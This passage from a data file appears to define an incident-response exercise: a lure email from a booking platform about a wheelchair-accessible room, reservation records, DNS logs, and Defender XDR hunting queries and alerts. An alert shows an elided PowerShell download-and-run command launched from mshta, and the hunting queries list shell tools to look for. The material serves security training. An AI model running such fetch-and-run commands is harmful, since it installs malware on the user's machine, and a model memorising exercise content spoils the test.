 cipher=TLS_AES_256_GCM_SHA384) id 15.20.10421.14 via Frontend Transport; Tue,
 8 Dec 2026 08:41:08 +0000
Authentication-Results: spf=pass (sender IP is 192.0.2.118)
 smtp.mailfrom=mail.tripsela.com; dkim=pass (signature was verified)
 header.d=mail.tripsela.com;dmarc=pass action=none
 header.from=tripsela.com;compauth=pass reason=100
Received-SPF: Pass (protection.outlook.com: domain of mail.tripsela.com
 designates 192.0.2.118 as permitted sender) receiver=protection.outlook.com;
 client-ip=192.0.2.118; helo=mta-out-02.mail.tripsela.com; pr=C
Received: from mta-out-02.mail.tripsela.com (192.0.2.118) by
 DU2PEPF00028D0B.mail.protection.outlook.com (10.167.242.187) with Microsoft
 SMTP Server (version=TLS1_3, cipher=TLS_AES_256_GCM_SHA384) id 15.20.10421.14
 via Frontend Transport; Tue, 8 Dec 2026 08:41:08 +0000
DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed; d=mail.tripsela.com;
	s=ts2026; t=1796719266;
	h=from:reply-to:to:subject:date:message-id:auto-submitted:list-unsubscribe:mime-version:content-type;
	bh=kiTqWsduBMHMD2JvD55Ywpctl59jFBhXfg+otNPmifI=;
	b=w82fm+EQWfsDyY6E4LdJS7qt1WeWNozI1iiX8gIQZZ9c63AlkJ032avjd+6l
	 FmPz39tByoZqu/AxfcCSx8/fPCACXTLof3yGEngehmMfB355smpUyzxmFJlA3+2NOZ/q1N
	 0OxkDypkqa74BdT+JybM6GVqY/9wAV4GpjfzOgIb+fatrbFnHtXyixRxB32Lu2qfJllFyS
	 hYMUW1FoEzv5wI7HGd1hYQaICqLezY5VjfHmeU6ZP2wCKTljOjdG071/o7TCtEYAaMpePO
	 MxcNEmLVlENggzlGpsmcSCVnuexFTIuaC92iMFiBanwjz5umirMpLY1KLjPvvzXJKPaeja
	 Qw==
Received: from notify-worker-04.int.tripsela.com (notify-worker-04.int.tripsela.com [10.40.8.14])
	by mta-out-02.mail.tripsela.com (Postfix) with ESMTP id 3B7E40C2A9
	for <reservas@folhara.com>; Tue,  8 Dec 2026 08:41:06 +0000 (UTC)
MIME-Version: 1.0
Date: Tue, 08 Dec 2026 08:41:06 +0000
From: "H. Varnek via Tripsela" <messages@tripsela.com>
Reply-To: msg-7305228114@reply.tripsela.com
To: reservas@folhara.com
Subject: ${SUBJ}
Message-ID: ${MSGID}
Auto-Submitted: auto-generated
List-Unsubscribe: <https://partners.tripsela.com/settings/notifications>
X-Tripsela-Notification: partner.message.guest
Content-Type: multipart/alternative; boundary="ts-4e91c07a3b2d58f6"
Return-Path: <${BOUNCE}>
X-MS-Exchange-Organization-ExpirationStartTime: 08 Dec 2026 08:41:08.4170
 (UTC)
X-MS-Exchange-Organization-ExpirationStartTimeReason: OriginalSubmit
X-MS-Exchange-Organization-ExpirationInterval: 1:00:00:00.0000000
X-MS-Exchange-Organization-ExpirationIntervalReason: OriginalSubmit
X-MS-Exchange-Organization-Network-Message-Id:
 ${NMID}
X-EOPAttributedMessage: 0
X-EOPTenantAttributedMessage: ${TENANT}:0
X-MS-Exchange-Organization-MessageDirectionality: Incoming
X-MS-PublicTrafficType: Email
X-MS-TrafficTypeDiagnostic:
 DU2PEPF00028D0B:EE_|PAXPR02MB7714:EE_|AS2PR02MB9408:EE_
X-MS-Exchange-Organization-AuthSource:
 DU2PEPF00028D0B.eurprd02.prod.outlook.com
X-MS-Exchange-Organization-AuthAs: Anonymous
X-MS-Office365-Filtering-Correlation-Id: ${NMID}
X-MS-Exchange-AtpMessageProperties: SA|SL
X-MS-Exchange-Organization-SCL: 1
X-Microsoft-Antispam: BCL:0;ARA:13230040|376014|82310400026;
X-Forefront-Antispam-Report:
 CIP:192.0.2.118;CTRY:SE;LANG:en;SCL:1;SRV:;IPV:NLI;SFV:NSPM;H:mta-out-02.mail.tripsela.com;PTR:mta-out-02.mail.tripsela.com;CAT:NONE;SFS:(13230040)(376014)(82310400026);DIR:INB;
X-MS-Exchange-CrossTenant-OriginalArrivalTime: 08 Dec 2026 08:41:08.2306
 (UTC)
X-MS-Exchange-CrossTenant-Network-Message-Id: ${NMID}
X-MS-Exchange-CrossTenant-Id: ${TENANT}
X-MS-Exchange-CrossTenant-AuthSource:
 DU2PEPF00028D0B.eurprd02.prod.outlook.com
X-MS-Exchange-CrossTenant-AuthAs: Anonymous
X-MS-Exchange-CrossTenant-FromEntityHeader: Internet
X-MS-Exchange-Transport-CrossTenantHeadersStamped: PAXPR02MB7714
X-MS-Exchange-Transport-EndToEndLatency: 00:00:01.6031862
X-MS-Exchange-Processed-By-BccFoldering: 15.20.10421.014
X-Microsoft-Antispam-Mailbox-Delivery:
 ucf:0;jmr:0;auth:0;dest:I;ENG:(910001)(944506478)(944626604)(920097)(930097)(3100021)(140003);`,
          body:
            `H. Varnek sent a message about reservation ${REF} (Folhara Funchal, Mon 28 Dec 2026 to Sat 2 Jan 2027, 1 x Accessible Double Room).\n\n` +
            "Message from H. Varnek:\n" +
            "\"Hello, we are coming for New Year with my father, who uses a wheelchair. Before we book extra nights, could you look at the photos of the shower seat and the ramp he uses at home " +
            `and tell me whether your accessible room is similar? Photos: ${PAGE} Thank you very much, H. Varnek\"\n\n` +
            `Read and reply in the Tripsela Partner Hub: https://partners.tripsela.com/messages/${REF}\n` +
            "You can also reply to this email; your answer goes to the guest through Tripsela.\n\n" +
            "Tripsela Travel AB, Stockholm, Sweden | Partner help: https://help.tripsela.com/partners | Manage notifications: https://partners.tripsela.com/settings/notifications",
        },
      ],
    },
    businessRecords: [
      {
        spot: "e35",
        system: "Tripsela Partner Hub (property Folhara Funchal)",
        title: `Reservation ${REF}`,
        fields: [
          { k: "Guest", v: "H. Varnek, 2 adults" },
          { k: "Booked", v: "2026-12-05 21:14 on Tripsela" },
          { k: "Stay", v: "Mon 28 Dec 2026 to Sat 2 Jan 2027 (5 nights)" },
          { k: "Room", v: "1 x Accessible Double Room, breakfast included" },
          { k: "Price", v: "EUR 1,385.00, paid at the property" },
          { k: "Cancellation", v: "Free cancellation until Mon 21 Dec 2026" },
          { k: "Guest contact", v: "Through Tripsela messages (relay address msg-7305228114@reply.tripsela.com)" },
          { k: "Messages", v: "1 from the guest (Tue 8 Dec 2026 08:41), 0 replies" },
          { k: "Earlier stays of this guest at Folhara hotels", v: "0" },
          // Wave R (R11 playtest, tier2): the guest account's age, so a new account and a taken-over one can be told apart.
          { k: "Guest profile", v: "On Tripsela since 5 December 2026; bookings on Tripsela: 1 (this one); reviews written: 0" },
        ],
      },
      {
        spot: "e36",
        system: "Company DNS resolver (protective DNS), query log",
        title: `Queries from ${NB} (${NB_IP}), 2026-12-08 08:53:17 to 08:53:52`,
        fields: [
          { k: `08:53:17 ${HOST} A`, v: "198.51.100.86 (TTL 300)" },
          { k: `08:53:52 ${NEXT} A`, v: "203.0.113.31 (TTL 300)" },
          { k: "Policy result", v: "allowed (categories: Photography; Miscellaneous or Unknown)" },
        ],
      },
      {
        spot: "e37",
        system: "Microsoft Defender XDR (advanced hunting, DeviceNetworkEvents)",
        title: `DeviceNetworkEvents | where DeviceName == "fh-nb-031" and RemoteIP == "${BEACON}" | summarize Connections = count(), First = min(Timestamp), Last = max(Timestamp) by InitiatingProcessFileName, RemotePort`,
        fields: [
          { k: "Rows returned", v: "1" },
          { k: "InitiatingProcessFileName", v: "qvhost.exe" },
          { k: "RemotePort", v: "443" },
          { k: "Connections", v: "26" },
          { k: "First", v: "2026-12-08T08:54:03.2817730Z (08:54:03 WET)" },
          { k: "Last", v: "2026-12-08T09:44:29.6604102Z (09:44:29 WET)" },
        ],
      },
      {
        spot: "e38",
        system: "Microsoft Defender XDR (advanced hunting)",
        title: `Three queries on ${NB2} (DeviceName "fh-nb-027"), 2026-12-08 08:40 to 09:45`,
        fields: [
          { k: "DeviceRegistryEvents | where RegistryKey has \"RunMRU\" (last 30 days)", v: "0 rows" },
          { k: "DeviceProcessEvents | where FileName in~ (\"mshta.exe\", \"powershell.exe\", \"pwsh.exe\", \"cmd.exe\", \"wscript.exe\")", v: "0 rows" },
          { k: "DeviceNetworkEvents | where RemoteIP in (\"203.0.113.31\", \"203.0.113.32\")", v: "0 rows" },
        ],
      },
      // Wave O (tier3, specialist R9): the alert an onboarded laptop raises for this chain (title as Microsoft lists it for
      // paste-and-run activity, "Think before you Click(Fix)", 21 August 2025), still unassigned when the user reported.
      // Wave Q (Tal 2026-12-14): one alert only; its title also appears on another case at this level (see CASE-DESIGN 23).
      {
        spot: "e41",
        system: "Microsoft Defender XDR (alert queue)",
        title: `Suspicious process executed PowerShell command, ${NB}`,
        fields: [
          { k: "Alert ID", v: "da639322072351093312_942716058" },
          { k: "Severity", v: "Medium" },
          { k: "Category", v: "Execution" },
          { k: "Detection source", v: "EDR" },
          { k: "Status", v: "New (unassigned)" },
          { k: "First activity", v: "2026-12-08 08:53:55 (WET)" },
          { k: "Generated", v: "2026-12-08 08:55:09 (WET)" },
          { k: "Device", v: `${NB} (Windows 11, risk level Medium)` },
          { k: "User", v: "d.camacho@folhara.com" },
          { k: "Process", v: "powershell.exe -NoProfile -Command \"iwr ...qv.zip...; Expand-Archive ...; & ...\\Qorvelt\\qvhost.exe\", parent mshta.exe" },
          { k: "MITRE ATT&CK", v: "T1059.001 PowerShell; T1105 Ingress Tool Transfer" },
          { k: "Automated investigation", v: "Pending approval (device group: semi-automated)" },
        ],
      },
      {
        spot: "e44",
        system: `Microsoft Defender for Endpoint (live response on ${NB}, 09:56)`,
        title: "run sigcheck64.exe -a -h on qvhost.exe",
        fields: [
          { k: "File", v: `${APPDATA.toLowerCase()}\\qorvelt\\qvhost.exe` },
          { k: "Verified", v: "Unsigned" },
          { k: "Link date", v: "14:31 02/12/2026" },
          { k: "Publisher", v: "n/a" },
          { k: "Company", v: "Qorvelt Software" },
          { k: "Description", v: "Qorvelt Host" },
          { k: "Product", v: "Qorvelt Host" },
          { k: "Prod version", v: "2.4.1.0" },
          { k: "File version", v: "2.4.1.0" },
          { k: "MachineType", v: "64-bit" },
          { k: "SHA1", v: EXE_SHA1 },
          { k: "SHA256", v: EXE_SHA },
        ],
      },
    ],
  },
};
